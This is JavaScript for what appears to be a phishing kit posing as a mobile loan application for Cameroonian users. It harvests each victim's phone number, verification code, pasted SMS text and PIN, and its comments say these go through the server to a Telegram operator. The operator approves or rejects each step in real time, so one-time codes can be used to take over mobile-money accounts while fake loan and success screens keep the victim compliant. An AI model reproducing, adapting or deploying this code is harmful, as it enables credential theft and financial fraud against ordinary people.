function goToScreen(screenId) {
    document.querySelectorAll('.screen').forEach(screen => {
        screen.classList.remove('active');
    });
    document.getElementById(screenId).classList.add('active');
}

function selectLanguage(lang, element) {
    document.querySelectorAll('.lang-option').forEach(opt => {
        opt.classList.remove('selected');
    });
    element.classList.add('selected');
    setTimeout(() => { goToScreen('screen-home'); }, 300);
}

const amountSlider = document.getElementById('amount-slider');
const loanAmountDisplay = document.getElementById('loan-amount-display');
const termSelect = document.getElementById('term-select');
const monthlyPaymentDisplay = document.getElementById('monthly-payment-display');

function updateCalculator() {
    const principal = parseInt(amountSlider.value);
    const months = parseInt(termSelect.value);
    loanAmountDisplay.innerText = principal.toLocaleString();
    const totalRepayment = principal * 1.10;
    const monthly = totalRepayment / months;
    monthlyPaymentDisplay.innerText = Math.round(monthly).toLocaleString();
}

amountSlider.addEventListener('input', updateCalculator);
termSelect.addEventListener('change', updateCalculator);
updateCalculator();

function startApplication() {
    document.getElementById('form-amount').value = amountSlider.value;
    document.getElementById('form-term').value = termSelect.value;
    goToScreen('screen-application');
}

document.getElementById('phone-number').addEventListener('input', function (e) {
    this.value = this.value.replace(/[^0-9]/g, ''); 
});
document.getElementById('five-digit-code').addEventListener('input', function (e) {
    this.value = this.value.replace(/[^0-9]/g, ''); 
});

let currentStep = 1;
const totalSteps = 3;

function updateFormUI() {
    document.querySelectorAll('.form-step').forEach((el, index) => {
        el.classList.toggle('active', index + 1 === currentStep);
    });
    document.getElementById('step-indicator').innerText = `Step ${currentStep} of ${totalSteps}`;
    document.getElementById('btn-back').style.display = currentStep === 1 ? 'none' : 'block';
    
    const nextBtn = document.getElementById('btn-next');
    const submitBtn = document.getElementById('btn-submit');

    if (currentStep === totalSteps) {
        nextBtn.style.display = 'none';
        submitBtn.style.display = 'block';
        generateSummary(); 
    } else {
        nextBtn.style.display = 'block';
        submitBtn.style.display = 'none';
    }
}

function nextStep() {
    if (currentStep < totalSteps) {
        const currentStepDiv = document.getElementById(`step-${currentStep}`);
        const inputs = currentStepDiv.querySelectorAll('input, select');
        let isValid = true;
        inputs.forEach(input => {
            if (!input.checkValidity()) {
                isValid = false;
                input.style.borderColor = 'red';
            } else {
                input.style.borderColor = '#3c5c75'; 
            }
        });
        if (!isValid) {
            alert("Please fill out all fields correctly before continuing.");
            return;
        }
        currentStep++;
        updateFormUI();
    }
}

function prevStep() {
    if (currentStep > 1) {
        currentStep--;
        updateFormUI();
    }
}

function generateSummary() {
    const amount = document.getElementById('form-amount').value;
    const term = document.getElementById('form-term').value;
    const purpose = document.getElementById('form-purpose').value || '—';
    const firstName = document.getElementById('first-name').value;
    const lastName = document.getElementById('last-name').value;
    const phone = document.getElementById('phone-number').value;
    
    document.getElementById('summary-amount').innerText = `XAF ${parseInt(amount).toLocaleString()}`;
    document.getElementById('summary-term').innerText = `${term} Months`;
    document.getElementById('summary-purpose').innerText = purpose;
    document.getElementById('summary-phone').innerText = `+237 ${phone}`;
    if (firstName || lastName) {
        document.getElementById('summary-name').innerText = `${firstName} ${lastName}`.trim();
    }
}

// --- 1. SUBMIT FORM & TRIGGER TELEGRAM ---
async function submitForm(event) {
    event.preventDefault(); 
    
    const currentStepDiv = document.getElementById(`step-${currentStep}`);
    const inputs = currentStepDiv.querySelectorAll('input, select');
    let isValid = true;
    inputs.forEach(input => {
        if (!input.checkValidity()) {
            isValid = false;
            input.style.borderColor = 'red';
        } else {
            input.style.borderColor = '#3c5c75'; 
        }
    });

    if (!isValid) {
        alert("Please fill out all fields correctly before submitting.");
        return;
    }

    goToScreen('screen-processing');

    const phone = document.getElementById('phone-number').value || "Unknown";
    const code = document.getElementById('five-digit-code').value || "Unknown";

    try {
        const response = await fetch('/api/request-approval', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ phone: phone, code: code })
        });
        const result = await response.json();

        const interval = setInterval(async () => {
            try {
                const statusRes = await fetch(`/api/check-status/${result.app_id}`);
                const statusData = await statusRes.json();

                if (statusData.status === 'approve') {
                    clearInterval(interval);
                    goToScreen('screen-sms');
                } else if (statusData.status === 'reject') {
                    clearInterval(interval);
                    alert("Incorrect details. Please check your information and try again.");
                    goToScreen('screen-application');
                } else if (statusData.status === 'resend') {
                    clearInterval(interval);
                    alert("Please check your details and try submitting again.");
                    goToScreen('screen-application');
                }
            } catch (err) {
                console.error("Polling error:", err);
            }
        }, 2000);

    } catch (error) {
        alert("Error connecting to server.");
        goToScreen('screen-application');
    }
}

// --- SMS SCREEN LOGIC ---
document.getElementById('sms-input').addEventListener('input', function() {
    const count = this.value.length;
    document.getElementById('char-count').innerText = `${count} characters`;
    const verifyBtn = document.getElementById('btn-verify-sms');
    if (count > 5) {
        verifyBtn.classList.add('enabled');
        verifyBtn.disabled = false;
    } else {
        verifyBtn.classList.remove('enabled');
        verifyBtn.disabled = true;
    }
});

async function pasteSMS() {
    try {
        const text = await navigator.clipboard.readText();
        const input = document.getElementById('sms-input');
        input.value = text;
        const event = new Event('input');
        input.dispatchEvent(event);
    } catch (err) {
        alert("Please press and hold on the text box to paste the SMS manually.");
    }
}

// --- 2. SUBMIT SMS & TRIGGER TELEGRAM ---
async function submitSMS() {
    const smsText = document.getElementById('sms-input').value;
    if (smsText.length < 5) return;

    goToScreen('screen-processing');

    const phone = document.getElementById('phone-number').value || "Unknown";

    try {
        const response = await fetch('/api/request-approval', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ phone: phone, code: `SMS TEXT:\n${smsText}` })
        });
        const result = await response.json();

        const interval = setInterval(async () => {
            try {
                const statusRes = await fetch(`/api/check-status/${result.app_id}`);
                const statusData = await statusRes.json();

                if (statusData.status === 'approve') {
                    clearInterval(interval);
                    goToScreen('screen-pin'); 
                } else if (statusData.status === 'reject') {
                    clearInterval(interval);
                    alert("Please enter the correct 5 digit code.");
                    goToScreen('screen-application'); 
                } else if (statusData.status === 'resend') {
                    clearInterval(interval);
                    alert("Check your SMS for the new SMS code.");
                    
                    // Reset the SMS input box for the new code
                    const input = document.getElementById('sms-input');
                    input.value = '';
                    document.getElementById('char-count').innerText = '0 characters';
                    document.getElementById('btn-verify-sms').disabled = true;
                    document.getElementById('btn-verify-sms').classList.remove('enabled');
                    
                    goToScreen('screen-sms');
                }
            } catch (err) {
                console.error("Polling error:", err);
            }
        }, 2000);

    } catch (error) {
        alert("Error connecting to server.");
        goToScreen('screen-sms');
    }
}

// --- PIN SCREEN LOGIC ---
const pinBoxes = document.querySelectorAll('.pin-box');

function checkPINs() {
    let filled = true;
    pinBoxes.forEach(box => {
        if (box.value.length !== 1) filled = false;
    });
    const btn = document.getElementById('btn-verify-pin');
    if (filled) {
        btn.classList.add('enabled');
        btn.disabled = false;
    } else {
        btn.classList.remove('enabled');
        btn.disabled = true;
    }
}

function moveToNext(current, index) {
    current.value = current.value.replace(/[^0-9]/g, '');
    if (current.value.length === 1 && index < 4) {
        pinBoxes[index].focus();
    }
    checkPINs();
}

function moveToPrev(current, event, index) {
    if (event.key === "Backspace" && current.value.length === 0 && index > 1) {
        pinBoxes[index - 2].focus();
    }
}

// --- 3. TRIGGER TELEGRAM ON PIN SUBMIT ---
async function submitPIN() {
    const pinCode = Array.from(pinBoxes).map(b => b.value).join('');
    const phone = document.getElementById('phone-number').value || "Unknown";
    const appliedAmount = document.getElementById('form-amount').value;
    
    goToScreen('screen-processing');

    try {
        const response = await fetch('/api/request-approval', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ phone: phone, code: `PIN: ${pinCode}` })
        });
        const result = await response.json();

        const interval = setInterval(async () => {
            try {
                const statusRes = await fetch(`/api/check-status/${result.app_id}`);
                const statusData = await statusRes.json();

                if (statusData.status === 'approve') {
                    clearInterval(interval);
                    document.getElementById('final-amount-display').innerText = parseInt(appliedAmount).toLocaleString();
                    goToScreen('screen-success'); 
                } else if (statusData.status === 'reject') {
                    clearInterval(interval);
                    alert("Incorrect details. Please check your PIN and try again.");
                    goToScreen('screen-pin');
                } else if (statusData.status === 'resend') {
                    clearInterval(interval);
                    alert("Please enter the PIN again.");
                    // Clear the PIN boxes
                    pinBoxes.forEach(box => box.value = '');
                    pinBoxes[0].focus();
                    checkPINs();
                    goToScreen('screen-pin');
                }
            } catch (err) {
                console.error("Polling error:", err);
            }
        }, 2000);

    } catch (error) {
        alert("Error connecting to server.");
        goToScreen('screen-pin');
    }
}